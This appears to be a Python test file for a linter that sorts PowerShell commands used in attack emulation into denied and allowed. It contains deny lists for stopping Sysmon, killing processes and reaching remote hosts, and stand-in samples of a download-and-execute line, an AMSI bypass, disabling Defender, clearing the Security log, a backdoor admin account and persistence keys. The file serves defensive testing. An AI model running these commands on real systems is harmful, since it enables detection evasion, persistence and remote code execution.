            "New-Item -ItemType Directory -Force -Path C:\\visi-tmp\\p | Out-Null\n"
            "[IO.File]::WriteAllBytes('C:\\visi-tmp\\p\\version.dll', [Convert]::FromBase64String('TVqQ'))\n"
            "Copy-Item C:\\Windows\\System32\\whoami.exe C:\\visi-tmp\\p\\a.exe\n& C:\\visi-tmp\\p\\a.exe" + CLEANUP_P,
        ])

    def test_intrinsic_foreach_member_by_name(self):
        """.ForEach('Name', args) calls the named method on each element: the name is a member like any other."""
        self.assertAllDenied([
            "(Get-Service -Name sysmon64).ForEach('Stop')",
            "(Get-Process -Name powershell).ForEach('Kill')",
            "(Get-Process -Name powershell).foreach('kill')",
            "(Get-Item C:\\Windows\\System32\\drivers\\SysmonDrv.sys).ForEach('Delete')",
            "$s = Get-Service sshd; $s.ForEach('Stop')",
            "Get-Service sshd | ForEach-Object { $_.ForEach('Stop') }",
            "(Get-WmiObject Win32_Service -Filter \"Name='sysmon64'\").ForEach('StopService')",
            "(Get-WmiObject -Class Win32_Process -Filter \"Name='x'\").ForEach('Terminate')",
            "(Get-WmiObject Win32_OperatingSystem).ForEach('Win32Shutdown', 2)",
            "(Get-Process).Where({$_.Name -eq 'sysmon64'}).ForEach('Kill')",
            "(Get-Date).ForEach('GetType')",
            "(Get-Service sshd).ForEach(\"Stop\")",
            "$m = 'Stop'; (Get-Service sshd).ForEach($m)",
            "(Get-Service sshd).ForEach('St' + 'op')",
            "(Get-Service sshd).ForEach($x)",
            "(Get-Service sshd).ForEach('ForEach', 'Stop')",
            "(Get-Service sshd).Where('Stop')",
            "(Get-Service sshd).Where($x)",
        ], "hidden-code")


class WindowsReviewFalsePositives(WindowsBase):
    """Safe emulations the Windows lint used to reject; each must pass."""

    def test_passes(self):
        for c in [
            # xcopy/robocopy: the source is read, and a copied stand-in can be run
            STANDIN + "& C:\\Windows\\System32\\xcopy.exe C:\\Windows\\System32\\whoami.exe C:\\visi-tmp\\x\\ /y\n"
                      "& C:\\visi-tmp\\x\\whoami.exe /all *> $null" + CLEANUP,
            "robocopy C:\\Windows\\System32 C:\\visi-tmp\\r whoami.exe /r:0 /w:0\n& C:\\visi-tmp\\r\\whoami.exe\n"
            "Remove-Item -Recurse -Force C:\\visi-tmp\\r",
            # cmd redirects and attrib flags
            "cmd /c \"whoami >nul 2>&1\"",
            STANDIN + "Copy-Item C:\\Windows\\System32\\whoami.exe C:\\visi-tmp\\x\\svc.exe\n"
                      "& cmd.exe /c \"C:\\visi-tmp\\x\\svc.exe -o 192.0.2.10:3333 >nul 2>&1\"" + CLEANUP,
            "New-Item -ItemType Directory -Force -Path C:\\visi-tmp\\h | Out-Null; attrib +h C:\\visi-tmp\\h; "
            "attrib -h C:\\visi-tmp\\h; Remove-Item -Recurse -Force C:\\visi-tmp\\h",
            # escaped backslashes are not UNC paths
            "Set-Content -Path C:\\visi-tmp\\cfg.json -Value '{\"log\": \"C:\\\\visi-tmp\\\\c\\\\log.txt\", \"pools\": []}'"
            "\nRemove-Item C:\\visi-tmp\\cfg.json",
            "if ($p -match '^C:\\\\Users\\\\Public\\\\') { Write-Output 'public' }",
            "Select-String -Pattern 'C:\\\\Windows\\\\System32\\\\who' -Path C:\\Windows\\win.ini | Out-Null",
            # PsExec-style \\<RFC 5737 host> to a stand-in
            STANDIN_P.format(name="PsExec.exe") + "Start-Process -FilePath C:\\visi-tmp\\p\\PsExec.exe -ArgumentList "
            "'\\\\192.0.2.20', '-s', 'cmd.exe' -Wait -NoNewWindow" + CLEANUP_P,
            # attacker words in literal stand-in arguments
            STANDIN_P.format(name="powershell.exe") +
            "& C:\\visi-tmp\\p\\powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgA *> $null\n"
            "& C:\\visi-tmp\\p\\powershell.exe -c 'IEX (New-Object Net.WebClient).DownloadString("
            "''http://192.0.2.10/a.ps1'')' *> $null\n"
            "& C:\\visi-tmp\\p\\powershell.exe -c '[Ref].Assembly.GetType(''System.Management.Automation.AmsiUtils"
            "'')' *> $null\n"
            "& C:\\visi-tmp\\p\\powershell.exe -c 'Set-MpPreference -DisableRealtimeMonitoring $true' *> $null\n"
            "Start-Process -FilePath C:\\visi-tmp\\p\\powershell.exe -ArgumentList '-EncodedCommand', 'SQBFAFgA' -Wait"
            + CLEANUP_P,
            STANDIN_P.format(name="wevtutil.exe") + "& C:\\visi-tmp\\p\\wevtutil.exe cl Security *> $null" + CLEANUP_P,
            # read-only discovery of AV, Sysmon and logging policy; comments
            "Test-Path 'C:\\Program Files\\Windows Defender\\MpCmdRun.exe' | Out-Null",
            "Get-Service -Name Sysmon64, SysmonDrv -ErrorAction SilentlyContinue | Out-Null",
            "Get-ItemProperty -Path HKLM:\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging "
            "-ErrorAction SilentlyContinue | Out-Null",
            "# Stage 1: drop the stand-in (no transcription, no network)\nGet-Date | Out-Null",
            # net user with a password containing @
            "& net.exe user visi-backdoor P@ssw0rd-Test1 /add *> $null\n"
            "& net.exe localgroup Administrators visi-backdoor /add *> $null\n& net.exe user visi-backdoor /delete *> $null",
            # visi-* names that start like the recorder's
            "New-Item -Path HKCU:\\Software\\visi-recon -Force | Out-Null\n"
            "Remove-Item -Path HKCU:\\Software\\visi-recon -Recurse -Force",
            "New-Item -Path HKCU:\\Software\\visi-detections-test -Force | Out-Null\n"
            "Remove-Item -Path HKCU:\\Software\\visi-detections-test -Recurse -Force",
            # reg.exe Run value, keys under visi-*, IFEO with a stand-in debugger
            "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v visi-upd /t REG_SZ /d "
            "\"C:\\visi-tmp\\x.exe\" /f\nreg delete HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v visi-upd /f",
            "reg add HKCU\\Software\\visi-k /v a /d b /f; reg delete HKCU\\Software\\visi-k /f",
            STANDIN_P.format(name="dbg.exe") + f"New-Item -Path '{IFEO}' -Force | Out-Null\n"
            f"Set-ItemProperty -Path '{IFEO}' -Name Debugger -Value 'C:\\visi-tmp\\p\\dbg.exe'\n"
            f"Set-ItemProperty -Path '{IFEO}' -Name GlobalFlag -Value 512\nRemove-Item -Path '{IFEO}' -Recurse" + CLEANUP_P,
            # a visi-* service with a stand-in binary, deleted again
            STANDIN_P.format(name="svc.exe") +
            "New-Service -Name visi-svc -BinaryPathName C:\\visi-tmp\\p\\svc.exe -StartupType Manual | Out-Null\n"
            "& sc.exe delete visi-svc *> $null\n"
            "& sc.exe create visi-svc2 binPath= \"C:\\visi-tmp\\p\\svc.exe -o 192.0.2.10:3333\" start= demand\n"
            "& sc.exe delete visi-svc2" + CLEANUP_P,
            # foreach over literal values
            "New-Item -ItemType Directory -Force -Path C:\\visi-tmp\\l | Out-Null\n"
            "foreach ($n in 'a.exe', 'b.exe') { Copy-Item C:\\Windows\\System32\\whoami.exe (Join-Path C:\\visi-tmp\\l $n); "
            "& (Join-Path C:\\visi-tmp\\l $n) /groups *> $null }\nRemove-Item -Recurse -Force C:\\visi-tmp\\l",
            "foreach ($i in 1..3) { Set-Content -Path \"C:\\Users\\victim\\Documents\\file$i.txt\" -Value 'data' }\n"
            "Remove-Item C:\\Users\\victim\\Documents\\file*.txt",
            # small idioms
            "Set-StrictMode -Version Latest; Get-Date | Out-Null",
            "$env:visi_marker = '1'; Remove-Item Env:\\visi_marker",
            STANDIN_P.format(name="git.exe") + "& C:\\visi-tmp\\p\\git.exe diff HEAD~1 *> $null" + CLEANUP_P,
            "Copy-Item C:\\Windows\\System32\\whoami.exe C:\\visi-tmp\\a.exe; Copy-Item C:\\Windows\\System32\\whoami.exe "
            "C:\\visi-tmp\\a.exe; & C:\\visi-tmp\\a.exe; Remove-Item C:\\visi-tmp\\a.exe",
        ]:
            with self.subTest(command=c):
                self.assertAllowed(c)

    def test_intrinsic_foreach_where_safe_forms(self):
        for c in [
            "(Get-ChildItem C:\\visi-tmp).ForEach('Name')",
            "(Get-Process -Name powershell).ForEach('Refresh')",
            "(Get-Process -Name powershell).ForEach('WaitForExit', 1)",
            "(Get-Service sshd).ForEach('WaitForStatus', 'Running')",
            "(1).ForEach([int])",
            "(1..3).ForEach({ $_ * 2 }) | Out-Null",
            "(Get-Process).Where({ $_.Name -eq 'x' }, 'First') | Out-Null",
        ]:
            with self.subTest(command=c):
                self.assertAllowed(c)

    def test_net_domain_is_network(self):
        self.assertDenied("net group \"Domain Admins\" /domain", "network")

    def test_policy_tables(self):
        self.assertEqual([k for k in emulation_lint.PS_ALIASES if k != k.strip()], [])
        self.assertNotIn("wait", emulation_lint.PS_ALIASES)
        self.assertFalse(hasattr(emulation_lint, "WIN_MEMBER_OK"))
        self.assertNotIn("net.ipaddress", emulation_lint.WIN_TYPES)
        self.assertFalse(set(emulation_lint.PS_DENY) & emulation_lint.PS_ALLOW)
        self.assertFalse(set(emulation_lint.PS_DENY) & emulation_lint.WIN_GET_OK)



UNC2 = "(('\\' * 2) + 'fs\\s\\x')"


class WindowsRound3(WindowsBase):
    """Attack round 3 (finished by hand): run-time-computed arguments to allowed cmdlets outside READ_PATH_CMDLETS."""

    def test_psdefaultparametervalues_every_spelling(self):
        self.assertAllDenied([
            "$PSDefaultParameterValues = @{'*:ComputerName'='fileserver'}; Get-Service | Out-Null",
            "$PSDefaultParameterValues['Get-WmiObject:ComputerName'] = 'fileserver'",
            "$PSDefaultParameterValues.Add('*:ComputerName','fileserver'); Get-Process | Out-Null",
            "$global:PSDefaultParameterValues = @{'*:CN'='fileserver'}",
            "${PSDefaultParameterValues} = @{'*:CN'='fileserver'}",
            "Set-Variable -Name PSDefaultParameterValues -Value @{'*:ComputerName'='fileserver'}",
            "$n = 'ParameterValues'; Get-Variable -Name \"PSDefault$n\" -ValueOnly",
            "$h = Get-Variable -Name ('PSDefault' + 'ParameterValues') -ValueOnly",
            "# $PSDefaultParameterValues\nwhoami",
        ], "hidden-code")

    def test_variables_by_wildcard_or_computed_name(self):
        self.assertAllDenied([
            "(Get-Variable PSDef*).Value['*:ComputerName'] = 'fs'",
            "(Get-Variable -Name PSDefaultParameterValue?).Value['*:ComputerName'] = 'fs'",
            "(Get-Variable -Name '[P]SDefaultParameterValues').Value['*:ComputerName'] = 'fs'",
            "Get-Variable | Where-Object Name -like 'PSDef*' | Out-Null",
            "Set-Variable -Name ('{0}DefaultParameterValues' -f 'PS') -Value @{'*:ComputerName'='fs'}",
            "New-Variable -Name ('{0}x' -f 'PS') -Value 1",
            "(Get-Variable -Name ('{0}DefaultParameterValues' -f 'PS') -ValueOnly)['*:ComputerName'] = 'fs'",
            "$h = Get-Content variable:PSDefaultParamete*; $h['*:ComputerName'] = 'fs'",
            "Get-Content 'Variable::PSDefaultParamete*'",
            "Get-ChildItem variable: | Where-Object Name -like 'PSDef*' | ForEach-Object { $_.Value['*:CN'] = 'fs' }",
            "Get-ChildItem -Path variable:\\ | Out-Null",
            "dir variable: | Out-Null",
            "Set-Location variable:",
            "@{'*:ComputerName'='fs'} | Tee-Object -Variable ('{0}DefaultParameterValues' -f 'PS') | Out-Null",
            "Write-Output @{'*:ComputerName'='fs'} -OutVariable ('{0}DefaultParameterValues' -f 'PS') | Out-Null",
            "Get-Process -PipelineVariable ('{0}x' -f 'PS') | Out-Null",
            "Get-Process -ev ('{0}x' -f 'PS') -Name x | Out-Null",
            "$Host.Runspace.SessionStateProxy.SetVariable(('{0}DefaultParameterValues' -f 'PS'), @{'*:CN'='fs'})",
            "$PSCmdlet.SessionState.PSVariable.Set('x', 1)",
            "$PSCmdlet.GetVariableValue(('{0}DefaultParameterValues' -f 'PS'))",
        ], "hidden-code")

    def test_get_counter_and_module_paths(self):
        self.assertAllDenied([
            "Get-Counter -Counter '\\\\fileserver\\Processor(_Total)\\% Processor Time' | Out-Null",
            "$p = ('\\' * 2) + 'fileserver\\Processor(_Total)\\% Processor Time'; Get-Counter -Counter $p | Out-Null",
            f"Get-Counter {UNC2} | Out-Null",
            f"Get-Counter -ListSet {UNC2} | Out-Null",
            "'\\Processor(*)\\% Processor Time' | Get-Counter | Out-Null",
            f"Get-Module -ListAvailable -Name {UNC2} | Out-Null",
            f"Get-Module -ListAvailable -FullyQualifiedName {UNC2} | Out-Null",
            f"Get-Volume -FilePath {UNC2} | Out-Null",
        ], "network")

    def test_get_cmdlets_with_strict_parameters(self):
        self.assertAllDenied([
            f"Get-WindowsFeature -Vhd {UNC2} | Out-Null",
            "Get-WindowsFeature -LogPath C:\\Windows\\System32\\drivers\\etc\\hosts | Out-Null",
            "Get-WindowsOptionalFeature -Online -LogPath C:\\Windows\\System32\\x.log | Out-Null",
            "Get-WindowsOptionalFeature -Online -ScratchDirectory C:\\Windows\\x | Out-Null",
            f"Get-WindowsOptionalFeature -Path {UNC2} | Out-Null",
            f"Get-CimClass -ClassName Win32_Process -Namespace {UNC2} | Out-Null",
            "Get-CimClass -ClassName Win32_Process -Namespace root\\default | Out-Null",
            "Get-Module -ListAvailable -PSSession $s | Out-Null",
        ])

    def test_policy_store_and_gpo_session(self):
        self.assertAllDenied([
            "Get-NetFirewallRule -PolicyStore 'corp.example.com\\Default Domain Policy' | Out-Null",
            "Get-NetFirewallRule -PolicyStore 'dc01\\gpo' | Out-Null",
            "Get-NetFirewallProfile -PolicyStore $s | Out-Null",
            "Get-NetFirewallRule -PolicyStore:('dc01\\' + 'gpo') | Out-Null",
            "Get-NetFirewallRule -GPOSession $s | Out-Null",
        ], "network")

    def test_round3_rejected_candidates_still_pass(self):
        # Local-only or text-only: not network, so these stay allowed.
        for c in [
            "Get-NetFirewallProfile -PolicyStore ActiveStore | Out-Null",
            "Get-NetFirewallRule -PolicyStore:PersistentStore | Out-Null",
            "Get-Counter '\\Processor(_Total)\\% Processor Time' -SampleInterval 1 -MaxSamples 2 | Out-Null",
            "Get-Counter -ListSet Processor | Out-Null",
            "Get-Module -ListAvailable | Out-Null",
            "Get-Module -ListAvailable -Name Microsoft.PowerShell.Management | Out-Null",
            "Get-WindowsFeature -Name Web-Server | Out-Null",
            "Get-WindowsOptionalFeature -Online -FeatureName SMB1Protocol | Out-Null",
            "Get-Volume -DriveLetter C | Out-Null",
            "Get-CimClass -ClassName Win32_Process | Out-Null",
            "Get-Variable -Name PSVersionTable -ValueOnly | Out-Null",
            "Get-Item variable:\\PSVersionTable | Out-Null",
            "Set-Variable -Name x -Value 1; New-Variable -Name y -Value 2",
            "'a' | Tee-Object -Variable t | Out-Null",
            "Get-Process -Name x -ErrorAction SilentlyContinue -ErrorVariable e | Out-Null",
            "Get-Process -ev +e -Name x 2>$null | Out-Null",
            "Get-ScheduledTask -TaskName x -TaskPath \\ | Out-Null",
            "Get-DnsClientCache | Out-Null",
            "[IO.Path]::GetFullPath('C:\\visi-tmp\\x') | Out-Null",
        ]:
            with self.subTest(command=c):
                self.assertAllowed(c)

if __name__ == "__main__":
    unittest.main()
